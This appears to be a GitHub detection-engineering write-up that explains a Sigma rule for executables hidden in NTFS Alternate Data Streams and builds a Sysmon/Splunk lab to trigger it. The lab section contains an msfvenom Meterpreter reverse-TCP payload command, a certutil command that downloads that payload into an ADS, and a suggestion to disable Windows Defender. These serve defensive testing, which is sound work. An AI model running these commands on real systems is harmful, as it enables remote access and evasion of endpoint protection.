<!-- Presentation layer only: original article text, code and image references retained. -->

<h1 align="center">Sigma-ADS</h1>
<p align="center"><strong>Hidden Executable In NTFS Alternate Data Stream</strong></p>
<p align="center"><code>Detection Engineering</code> · <code>Windows</code> · <code>Sigma</code> · <code>Sysmon</code> · <code>Splunk</code></p>
<p align="center"><a href="https://attack.mitre.org/techniques/T1564/004/"><strong>MITRE ATT&amp;CK · T1564.004</strong></a></p>

---

<a name="contents"></a>

### Contents

| Fundamentals | Detection | Research |
| :--- | :--- | :--- |
| [01 · Original Sigma Rule](#first-going-to-observe-sigma-rule) | [04 · Rule analysis](#about-sigma-rule) | [05 · Laboratory](#about-laboratory) |
| [02 · Alternate Data Streams](#about-ads) | [Detection logic](#check-the-logic-of-the-roll) | [06 · Conclusion](#at-the-end) |
| [03 · IMPHASH](#about-imphash) | [False positives](#part-3) | [07 · References](#refrences-) |

---

## Overview

Here, we are going to examine one of SIGMA’s simple roles, which contains some very valuable insights.

Despite its simplicity, this rule incorporates several key points that if properly understood can assist in a SOC environment by helping to identify specific attacks as well as suspicious or malicious behaviors.
These points cover concepts such as **IMPHASH (Import Hash)** and **ADS (Alternate Data Stream)** , as well as the significance and sensitivity surrounding the presence of **PE (Portable Executable)** files within an **ADS** structure. Such occurrences warrant investigation, as they may indicate the presence of a malicious file.

 
## [First Going to Observe SIGMA Rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/create_stream_hash/create_stream_hash_ads_executable.yml) 
```yaml
title: Hidden Executable In NTFS Alternate Data Stream
id: b69888d4-380c-45ce-9cf9-d9ce46e67821
status: test
description: Detects the creation of an ADS (Alternate Data Stream) that contains an executable by looking at a non-empty Imphash
references:
    - https://twitter.com/0xrawsec/status/1002478725605273600?s=21
author: Florian Roth (Nextron Systems), @0xrawsec
date: 2018-06-03
modified: 2023-02-10
tags:
    - attack.stealth
    - attack.s0139
    - attack.t1564.004
logsource:
    product: windows
    category: create_stream_hash
    definition: 'Requirements: Sysmon or equivalent configured with Imphash logging'
detection:
    selection:
        Hash|contains: 'IMPHASH='
    filter_main_null:
        Hash|contains: 'IMPHASH=00000000000000000000000000000000'
    condition: selection and not 1 of filter_main_*
falsepositives:
    - This rule isn't looking for any particular binary characteristics. As legitimate installers and programs were seen embedding hidden binaries in their ADS. Some false positives are expected from browser processes and similar.
level: medium
regression_tests_path: regression_data/rules/windows/create_stream_hash/create_stream_hash_ads_executable/info.yml
```


<p align="right"><a href="#contents">Back to contents ↑</a></p>
***
## About ADS
Let’s start with the concept of ADS, or "Alternate Data Stream." This feature allows Windows files to contain one or more additional data streams alongside their primary, standard content. Essentially, it is a feature of the NTFS file system that enables data to be hidden within another object, without altering the visible content or file size. By using commands such as `dir /r` and examining the `$DATA` attribute, one can identify exactly what data streams are associated with a given file.
ADS is highly significant for several reasons:
It is a feature that allows for the hidden of files within the filesystem and the MFT, an attacker can leverage it to establish persistence.
It enables attackers to Keep hidden sensitive data (such as information subject to HIPAA or GDPR regulations).
It complicates both the detection process for SOC teams and EDR solutions and the Incident Response (IR) process.
- Create Normal Directory

<p align="center">
  <img src="Pasted%20image%2020261207225522.png" alt="796" width="796">
</p>

- Create ASD file

<p align="center">
  <img src="Pasted%20image%2020261207225648.png" alt="796" width="796">
</p>

- Check The ADS File

<p align="center">
  <img src="Pasted%20image%2020261207225825.png" alt="796" width="796">
</p>



<p align="right"><a href="#contents">Back to contents ↑</a></p>
***

## About IMPHASH
**IMPHASH** focuses only on the executable’s import table, which contains information about the external functions and libraries used by the executable. Executables will have the same import table if they are variations of each other or compiled using the same basic build infrastructure. 
In Windows, when a PE file is executed, it invokes specific functions; the IMPHASH is derived based on these functions, which are located within the Import Table (or Import Directory). This is why, even when significant structural changes are made to malware, the IMPHASH often remains unchanged with the exception of malware that employs mechanisms such as Dynamic API resolution.
To identify PE files using IMPHASH which can be seen in Sysmon `EventID=15` it is best to look for hashes other than `00000000000000000000000000000000`. According to Sysmon documentation, this value appears when a file's format is undefined; however, in practice, it is assigned to files that lack a PE structure, as illustrated in the image below :

<p align="center">
  <img src="Pasted%20image%2020261207233053.png" alt="796" width="796">
</p>

- Sample related to raw logs : 
<p align="center">
  <img src="Pasted%20image%2020261207233614.png" alt="">
</p>

Of course, malicious files are not necessarily limited to the PE format, but here our focus is on PE files.

**But what is the key factor that makes IMPHASH so significant?**
In the structure of malware, while an attacker can easily modify the bits and the overall composition thereby changing its standard hash they cannot as easily alter its behavior. It is precisely because IMPHASH is derived from the behavior of the attacker and the malware that it proves so valuable to us.


<p align="right"><a href="#contents">Back to contents ↑</a></p>
***

> *Alright, now it’s time to dive into the mechanics & logic of the rule*
## About Sigma Rule
What is the main purpose of Rule?
Based on **[MITRE ATT&CK: T1564.004](https://attack.mitre.org/techniques/T1564/004/)**

**Rule Title:**
Hidden Executable In NTFS Alternate Data Stream

**The objective is to detect instances where an executable file is created or stored within an NTFS Alternate Data Stream (ADS).**

### Check the logic of the roll

#### Part 1
In this part 
```yaml
logsource:
    product: windows
    category: create_stream_hash
    definition: 'Requirements: Sysmon or equivalent configured with Imphash logging'
```

This section specifies what type of event the Rule is looking for:

| Parameters      | Values                            |
| --------------- | --------------------------------- |
| product         | Windows                           |
| category        | create_stream_hash                |
| definition      | Requires Sysmon or a similar tool |
| Imphash logging | Import Hash registration required |

`create_stream_hash` is a category in Sigma that relates to stream creation events involving a hash.
In Sysmon, this event is typically recorded as Event ID 15 - FileCreateStreamHash.

#### Part 2
- **Analysis of Selection and Filter in Sigma** :
```yaml

detection:
    selection:
        Hash|contains: 'IMPHASH='

    filter_main_null:
        Hash|contains: 'IMPHASH=00000000000000000000000000000000'

    condition: selection and not 1 of filter_main_*
```
This part is very important because is heart of rule logic and its condition 

**First One `Selection` :** Mean Select any Event where the value of the Hash field contains the string "IMPHASH=".

Example :
```text
SHA256=ABC123...
IMPHASH=7A1B2C3D4E5F...
```


**Second Part : `filter_main_null`**
This section identifies items for which the Imphash is zero.
A zero Imphash typically indicates that a valid Imphash could not be obtained for the content; for instance, the stream content of a PE file may not be parsable.


**Third and Important Section: `Condition`**
Pay close attention to this line:
- selection: The string `IMPHASH=` must be present.
- not 1 of filter_main_\*: None of the filters starting with `filter_main_` should match.
- Essentially, it is applying a `NOT` operation to that zero value we mentioned earlier which does not apply to PE files.

#### Part 3  
- **Reviewing False Positives**
```yaml
falsepositives:
    - This rule isn't looking for any particular binary characteristics.
      As legitimate installers and programs were seen embedding hidden
      binaries in their ADS. Some false positives are expected from
      browser processes and similar.
```

This part is very important.
Why might legitimate software exhibit such behavior?

For example:
- Some installers place executable files in ADS.
- Certain browsers create alternate streams when downloading files.
- File management tools and backup software may utilize ADS.

Of course, you should keep one distinction in mind:
The `Zone.Identifier`—which browsers typically create for the "Mark of the Web"—is a text-based stream; its mere presence does not indicate a hidden executable file.
This rule specifically looks for a non-zero `Imphash`, rather than just the creation of any Alternate Data Stream (ADS).
Consequently, the rule is not inherently prone to false positives, though it does require in-depth investigation whenever it is triggered.


<p align="right"><a href="#contents">Back to contents ↑</a></p>
***

## About Laboratory
In this section, we are not dealing with an expensive laboratory.
The prerequisites are as follows :  
- Splunk to Receive Logs
- A Windows client whose Sysmon logs are sent to Splunk
- A system with a suitable configuration for receiving Stream Hash logs

To avoid making the content too long, we will skip over basic steps such as installing Sysmon and setting up Splunk.

**Just two points based on experience:**
1. Ensure that Sysmon has sufficient access on the client system so it can properly collect logs, Command for do this :
```powershell
	wevtutil sl Microsoft-Windows-Sysmon/Operational `
	/ca:"O:BAG:SYD:(A;;0x5;;;SY)(A;;0x5;;;BA)(A;;0x1;;;NS)"
```

2. To ensure Sysmon logs are correctly ingested and parsed, install the Sysmon TA (Technical Add-on) on both your Splunk client and server.


### First section of the laboratory : Ready for logging space
Although reference configurations such as Sysmon Modular may already include Event ID 15 (FileCreateStreamHash), their filtering conditions can restrict which named streams are logged.

<p align="center">
  <img src="Pasted%20image%2020261208005022.png" alt="796" width="796">
</p>


For our testing purposes, these predefined conditions may not capture all the events we want to monitor. Therefore, it is preferable to review and customize the existing filtering rules according to the specific detection requirements.
In this scenario, we add an independent `TargetFilename` condition to match files ending with `:Zone.Identifier`, allowing Sysmon to include these Alternate Data Stream (ADS) events in its logging process.
Therefore, let’s add a separate rule so that all `Zone.Identifier`s are recorded, without the current content-based restrictions.


Run PowerShell as an Administrator and assign your configuration path to the `$Config` variable :
```powershell
$Config = "C:\Sysmon\sysmonconfig.xml"

# Backup
Copy-Item $Config "$Config.bak" -Force

# Read configuration
$Content = Get-Content $Config -Raw

# Find FileCreateStreamHash section
$Pattern = '(?s)(<FileCreateStreamHash\b[^>]*>)(.*?)(</FileCreateStreamHash>)'

if ($Content -notmatch $Pattern) {
    throw "FileCreateStreamHash section not found!"
}

# Add independent Zone.Identifier filter
$NewRule = "`r`n        <TargetFilename condition=`"end with`">:Zone.Identifier</TargetFilename>"

$Content = [regex]::Replace(
    $Content,
    $Pattern,
    {
        param($m)
        $m.Groups[1].Value +
        $m.Groups[2].Value +
        $NewRule +
        "`r`n      " +
        $m.Groups[3].Value
    },
    1
)

# Validate XML before saving
[xml]$Validation = $Content

Set-Content -Path $Config -Value $Content -Encoding UTF8

Write-Host "Configuration updated successfully."
```


***

### Second section of the laboratory : 
In this section, we will examine files containing ADS using two methods: first, through a simple simulation designed solely to convey the concept, and second, by using Metasploit, which more closely resembles the behavior of an actual attacker.

#### Part 1 of simulation - Just For Analysis The Concept 
Here, we will simulate this behavior using just a few commands that create an ADS file, and then view the corresponding logs in Splunk.

We run these commands on CMD :
1. `dir /r C:\Lab`
2. `echo This is the original file > C:\Lab\test.exe`
3. `echo This is hidden data > C:\Lab\test.exe:secret.exe`
4. `echo Another hidden stream > C:\Lab\test.exe:payload.dat`
5. `dir /r C:\Lab` 

The You Can See Them :
	
<p align="center">
  <img src="Pasted%20image%2020261208233332.png" alt="">
</p>

And This In Your Splunk :
<p align="center">
  <img src="Pasted%20image%2020261208233525.png" alt="760" width="760">
</p>




- #### Part 2 of simulation - Test With Metasploit Payload 
	In this section, we want to create a simulation that more closely resembles the behavior of an attacker.
We use the **Metasploit** tool to generate a payload, and the `certutil` process acting as a **LOLBIN** to download the desired payload.

###### First We Generate Our Payload With MSFVENOM :
```
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.152.139 LPORT=443 -f exe > /var/www/html/bad.exe
```
![750](Pasted%20image%2020261208234249.png)

- Point : Its important you start your **Apache** web-service before set your payload on HTML publish path.

###### Second we going to download our Payload with certutil.exe process :
```
certutil.exe -urlcache -split -f http://192.168.152.139/bad.exe bad.txt:bad.exe
```
![](Pasted%20image%2020261208234703.png)

Point_2 : Windows Defender might prevent the download at this stage; however, since our process is for testing purposes and poses no risk, we can disable it if any issues arise.


###### Third we going to check Splunk logs :
**EventCode=15** 
 Most Important UseCase Belong to Our Scenario & Sigma Rule :
```spl
index=sysmon EventCode=15
| where like(Hash, "%IMPHASH=%")
    AND NOT like(Hash, "%IMPHASH=00000000000000000000000000000000%")
| table EventCode User Image ProcessGuid TargetFilename IMPHASH
```

<p align="center">
  <img src="Pasted%20image%2020261208235211.png" alt="">
</p>

<p align="center">
  <img src="Pasted%20image%2020261208235218.png" alt="">
</p>


**EventCode=1** (With Full CommandLine)
```spl
index=sysmon   process_path="*certutil.exe*" CommandLine="*urlcache*" EventCode=1 
| table  User IMPHASH process_path CommandLine ParentCommandLine
```

<p align="center">
  <img src="Pasted%20image%2020261208235558.png" alt="">
</p>

<p align="center">
  <img src="Pasted%20image%2020261208235601.png" alt="">
</p>



**EventCode=11** 
```spl
index=sysmon   process_path="*certutil.exe*"  EventID=11 | table  User process_path file_path file_name TargetFilename
```

<p align="center">
  <img src="Pasted%20image%2020261209000325.png" alt="">
</p>

<p align="center">
  <img src="Pasted%20image%2020261209000329.png" alt="">
</p>



<p align="right"><a href="#contents">Back to contents ↑</a></p>
***

## At The End
Finally, thank you for taking the time to review this project. While there are certainly other topics related to Detection Engineering that could have been included, our goal was to examine a specific Sigma rule and its underlying logic including components such as ADS files and IMPHASH and to gain a solid understanding of `EventCode=15`.

I would appreciate it if you could share your thoughts with me.







<p align="right"><a href="#contents">Back to contents ↑</a></p>

---
## Refrences :
https://github.com/SigmaHQ/sigma/blob/master/rules/windows/create_stream_hash/create_stream_hash_ads_executable.yml
https://attack.mitre.org/techniques/T1564/004/
https://attack.mitre.org/detectionstrategies/DET0432/#AN1206
https://developer.ibm.com/articles/alternate-data-streams/
https://www.cybertriage.com/blog/intro-to-imphash-for-dfir-fuzzy-malware-matching/#What%20is%20an%20ImpHash
https://dev.to/itsmegsg/ads-alternate-data-streams-beginner-friendly-poc-27m4

---

<p align="center"><a href="#contents">Back to contents ↑</a></p>
